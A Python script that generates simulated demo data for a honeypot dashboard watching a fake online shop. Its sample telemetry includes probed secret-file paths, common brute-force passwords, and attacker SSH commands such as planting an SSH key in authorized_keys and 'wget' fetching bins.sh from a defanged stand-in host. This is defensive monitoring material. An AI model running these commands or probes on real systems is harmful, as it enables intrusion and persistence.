#!/usr/bin/env python3
"""Write dashboard/demo-stats.json: SIMULATED numbers for previewing the layout.

The file sets "demo": true, and the dashboard shows a "Demo data" banner
whenever it loads it. It is never used once the real stats.json exists.
"""
import json
import math
import os
import random
from datetime import datetime, timedelta, timezone

r = random.Random(7)
now = datetime.now(timezone.utc).replace(minute=0, second=0, microsecond=0)
hours = []
for i in range(167, -1, -1):
    t = now - timedelta(hours=i)
    base = 260 + 120 * math.sin(i / 24 * 2 * math.pi) + r.gauss(0, 40)
    spike = 1400 if i in (52, 53) else 0
    hours.append({"t": t.strftime("%Y-%m-%dT%H:00Z"), "n": max(0, int(base + spike))})
places = [("Ashburn", "United States", 39.0, -77.5, 9100), ("Amsterdam", "Netherlands", 52.4, 4.9, 6200),
          ("Frankfurt am Main", "Germany", 50.1, 8.7, 5400), ("Singapore", "Singapore", 1.3, 103.8, 4300),
          ("Beijing", "China", 39.9, 116.4, 3900), ("Moscow", "Russia", 55.8, 37.6, 3100),
          ("Sao Paulo", "Brazil", -23.5, -46.6, 2200), ("Hanoi", "Vietnam", 21.0, 105.9, 1900),
          ("Mumbai", "India", 19.1, 72.9, 1700), ("Seoul", "South Korea", 37.6, 127.0, 1300),
          ("London", "United Kingdom", 51.5, -0.1, 1200), ("Santa Clara", "United States", 37.4, -122.0, 1100),
          ("Paris", "France", 48.9, 2.4, 900), ("Jakarta", "Indonesia", -6.2, 106.8, 800),
          ("Johannesburg", "South Africa", -26.2, 28.0, 400), ("Sydney", "Australia", -33.9, 151.2, 350),
          ("Toronto", "Canada", 43.7, -79.4, 600), ("Istanbul", "Turkey", 41.0, 29.0, 500),
          ("Kyiv", "Ukraine", 50.5, 30.5, 450), ("Hong Kong", "Hong Kong", 22.3, 114.2, 1500)]
stats = {
    "demo": True,
    "generated_at": datetime.now(timezone.utc).isoformat(timespec="seconds").replace("+00:00", "Z"),
    "launch_at": (now - timedelta(days=7)).isoformat().replace("+00:00", "Z"),
    "shop_name": "Copperwick Candle Co.",
    "totals": {"requests": sum(h["n"] for h in hours), "unique_ips": 4213, "countries": 71, "login_attempts": 18342,
               "fake_logins_succeeded": 37, "downloads": 64, "fake_people_released": 588400, "decoy_key_uses": 241, "decoy_key_users": 84, "people_files_completed": 56, "people_files_partial": 5, "people_files_started": 64,
               "config_files_taken": 410, "upload_attempts": 22,
               "pingback_attempts": 140, "tracker_hits": 9, "tracker_hits_high": 6, "minutes_to_first_request": 11.5},
    "hourly": hours,
    "daily": [{"d": d, "n": sum(h["n"] for h in hours if h["t"].startswith(d))} for d in sorted({h["t"][:10] for h in hours})],
    "changes": [{"t": (now - timedelta(days=4, hours=6)).strftime("%Y-%m-%dT%H:%M:%SZ"), "id": "logins"}],
    "bot_groups": 27,
    "loop": {"looked_ips": 1630, "took_ips": 388, "used_ips": 92, "spam_addresses": 118, "first_use": {"median_minutes": 4.2, "matched": 31}},
    "incident": {"day": (now - timedelta(days=2)).strftime("%Y-%m-%d"), "country": "Netherlands", "network": "server", "stole": "settings", "steps": [
        {"what": "planted_secret_reused_ssh", "minutes": 1.4, "uses": 2, "goals": [], "from": "Netherlands", "same_ip": True},
        {"what": "aws_canary_key_used", "minutes": 4.6, "uses": 6, "goals": ["Check whether the key works", "Send email or texts"],
         "from": "Russia", "same_ip": False}]},
    "top_paths": [{"label": p, "n": n, "ips": n // 12} for p, n in [
        ("/wp-login.php", 15120), ("/xmlrpc.php", 9800), ("/.env", 4100), ("/wp-content/plugins/revslider/readme.txt", 1900),
        ("/wp-config.php.bak", 1300), ("/wp-json/wp/v2/users", 1250), ("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", 980),
        ("/.git/config", 870), ("/backup.sql", 410), ("/wp-content/uploads/", 260)]],
    "top_usernames": [{"label": u, "n": n, "ips": n // 9} for u, n in [
        ("admin", 9800), ("copperwick", 3100), ("administrator", 1400), ("shopmanager", 900), ("test", 420), ("user", 300)]],
    "top_passwords": [{"label": p, "n": n, "ips": n // 9} for p, n in [
        ("123456", 2100), ("admin", 1700), ("password", 1500), ("admin123", 1200), ("12345678", 900),
        ("qwerty", 700), ("Password1", 520), ("wordpress", 400)]],
    "techniques": [{"id": t, "name": name, "n": n, "ips": n // 10} for t, name, n in [
        ("T1110", "Brute Force", 18342), ("T1595.002", "Active Scanning: Vulnerability Scanning", 12100),
        ("T1552.001", "Unsecured Credentials: Credentials In Files", 6800), ("T1589", "Gather Victim Identity Information (user enumeration)", 1700),
        ("T1190", "Exploit Public-Facing Application", 1450), ("T1213", "Data from Information Repositories", 64),
        ("T1078", "Valid Accounts", 37), ("T1505.003", "Server Software Component: Web Shell", 22)]],
    "countries": [{"code": "XX", "name": n, "c": 0, "n": c} for n, c in [
        ("United States", 11400), ("Netherlands", 6200), ("Germany", 5400), ("Singapore", 4300), ("China", 3900),
        ("Russia", 3100), ("Brazil", 2200), ("Vietnam", 1900), ("India", 1700), ("Hong Kong", 1500)]],
    "networks": [{"asn": a, "org": o, "n": n} for a, o, n in [
        (14061, "DIGITALOCEAN-ASN", 7200), (16509, "AMAZON-02", 5100), (24940, "Hetzner Online GmbH", 3800),
        (4134, "Chinanet", 2600), (45102, "Alibaba US Technology Co., Ltd.", 1900), (63949, "Akamai Connected Cloud", 1500)]],
    "map": [{"lat": la, "lon": lo, "n": n, "ips": n // 20, "city": c, "country": k} for c, k, la, lo, n in places],
    "loot_by_kind": {"secrets": 4100, "sql": 410, "csv": 37},
    "trackers": {"by_type": {}, "recent": [
        {"ts": (now - timedelta(hours=3)).isoformat().replace("+00:00", "Z"), "tracker": "planted_secret_reused", "confidence": "high",
         "issued_from": "Netherlands", "seen_from": "Russia", "hours_after_theft": 18.5, "source": "wp-login"},
        {"ts": (now - timedelta(hours=9)).isoformat().replace("+00:00", "Z"), "tracker": "aws_canary_key_used", "confidence": "high",
         "source": "aws", "uses": 21, "goals": ["Send email or texts"], "seen_from": "France"},
        {"ts": (now - timedelta(hours=30)).isoformat().replace("+00:00", "Z"), "tracker": "email_to_marker_address", "confidence": "high",
         "issued_from": "Germany", "hours_after_theft": 61.0, "source": "email"},
        {"ts": (now - timedelta(hours=40)).isoformat().replace("+00:00", "Z"), "tracker": "customer_account_used", "confidence": "medium",
         "seen_from": "Vietnam", "source": "xmlrpc:wp.getUsersBlogs"},
    ], "by_country": [{"label": "France", "n": 148, "hits": 31}, {"label": "Russia", "n": 61, "hits": 22},
                      {"label": "Vietnam", "n": 32, "hits": 9}], "fastest_hours": 0.05},
    "wanted": [{"label": a, "n": n, "ips": n // 12} for a, n in [
        ("Ways to log in", 21900), ("Passwords and secret files", 9800), ("Looking at the shop", 7200),
        ("Other pages and probes", 4300), ("Known security holes", 2100), ("Customer files and backups", 1184)]],
    "intent": {"aws_key": [{"label": "Check whether the key works", "n": 61, "uses": 140, "actions": ["GetCallerIdentity"]},
                           {"label": "Send email or texts", "n": 38, "uses": 71, "actions": ["GetAccount", "GetSendQuota"]},
                           {"label": "Find or start servers", "n": 12, "uses": 30, "actions": ["DescribeInstances", "RunInstances"]}],
               "aws_key_ips": 84,
               "aws_key_ips_unrecorded": 0,
               "ssh": [{"label": "Check what the machine is", "n": 940},
                       {"label": "Install a program", "n": 310},
                       {"label": "Look for or run crypto miners", "n": 120}],
               "ssh_ips": 1105},
    "mail": {"published_addresses": 1600000, "received": 212, "by_kind": {"stable": 0, "marker": 143, "control": 6, "other_ours": 63},
             "addresses_hit": {"stable": 0, "control": 4, "marker": 118},
             "rate_per_address": {"published": 0.0059, "control": 0.002, "lift": 2.95}},
    "campaigns": [
        {"kind": "SSH commands", "label": "cd ~; chattr -ia .ssh; lockr -ia .ssh → cd ~ && rm -rf .ssh && mkdir .ssh && echo \"ssh-rsa AAAA…\" >> .ssh/authorized_keys → cat /proc/cpuinfo | grep name | wc -l",
         "steps": 3, "ips": 612, "countries": 41, "networks": 188, "top_country": "China", "first_seen": "2026-12-01", "last_seen": "2026-12-21"},
        {"kind": "web requests", "label": "/ → /wp-login.php → /xmlrpc.php → /.env → /wp-config.php.bak",
         "steps": 5, "ips": 133, "countries": 18, "networks": 40, "top_country": "United States", "first_seen": "2026-12-02", "last_seen": "2026-12-21"},
        {"kind": "web requests", "label": "/.env → /.git/config → /.aws/credentials",
         "steps": 3, "ips": 57, "countries": 9, "networks": 14, "top_country": "Netherlands", "first_seen": "2026-12-05", "last_seen": "2026-12-20"}],
    "reputation": {"checked": 860, "pct_already_reported": 71.2, "pct_unknown": 28.8, "pct_high_confidence_abuser": 44.0,
                   "tor_exits": 6, "usage_types": [{"label": "Data Center/Web Hosting/Transit", "n": 590},
                                                   {"label": "Fixed Line ISP", "n": 160}, {"label": "Mobile ISP", "n": 41},
                                                   {"label": "Unknown", "n": 69}]},
    "reports": {"ips": 212, "new_ips": 31, "last_day": "2026-12-21"},
    "ssh": {"connections": 48210, "unique_ips": 2140, "login_attempts": 61870, "fake_logins_succeeded": 9120,
            "sessions_with_commands": 3380, "commands": 21455, "download_attempts": 612, "file_uploads": 41,
            "tunnel_requests": 0,
            "replay": {"ips": 612, "commands": [
                {"cmd": "uname -a", "goals": ["Check what the machine is"]},
                {"cmd": "cat /proc/cpuinfo | grep name | wc -l", "goals": ["Check what the machine is"]},
                {"cmd": "ps | grep '[Mm]iner'", "goals": ["Look for or run crypto miners"]},
                {"cmd": "cd /tmp; wget hxxp://203[.]0[.]113[.]44/bins.sh", "goals": ["Install a program"]},
                {"cmd": "rm -rf bins.sh", "goals": ["Delete files or stop programs"]}]},
            "top_commands": [{"label": "uname -a", "n": 2950, "ips": 1430},
                             {"label": "cat /proc/cpuinfo | grep name | wc -l", "n": 2410, "ips": 1210},
                             {"label": "cd ~; chattr -ia .ssh; lockr -ia .ssh", "n": 1220, "ips": 640},
                             {"label": "echo ssh-rsa AAAA... >> .ssh/authorized_keys", "n": 1180, "ips": 630},
                             {"label": "cd /tmp; wget hxxp://203.0.113[.]44/bins.sh", "n": 220, "ips": 41}],
            "top_usernames": [{"label": "root", "n": 30120, "ips": 1980}, {"label": "admin", "n": 4210, "ips": 820},
                              {"label": "ubuntu", "n": 2120, "ips": 540}, {"label": "user", "n": 1310, "ips": 400}],
            "top_passwords": [{"label": "123456", "n": 4120, "ips": 1200}, {"label": "password", "n": 1810, "ips": 760},
                              {"label": "admin", "n": 1420, "ips": 610}, {"label": "root", "n": 1210, "ips": 590}],
            "download_hosts": [{"label": "203.0.113[.]44", "n": 220, "ips": 41}, {"label": "malware[.]example", "n": 90, "ips": 12}],
            "clients": [{"label": "SSH-2.0-Go", "n": 30110}, {"label": "SSH-2.0-libssh2_1.11.0", "n": 9020},
                        {"label": "SSH-2.0-OpenSSH_9.6", "n": 2210}],
            "countries": [{"code": "CN", "name": "China", "n": 14200}, {"code": "US", "name": "United States", "n": 8100},
                          {"code": "NL", "name": "Netherlands", "n": 4100}]},
    "method": {"min_ips_to_publish_path": 3, "min_ips_to_publish_credential": 5, "min_ips_to_publish_command": 3, "customers": 20000,
               "control_addresses": 2000, "people_per_download": 10000},
}
out = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "dashboard", "demo-stats.json")
json.dump(stats, open(out, "w"), separators=(",", ":"))
print("wrote", out)
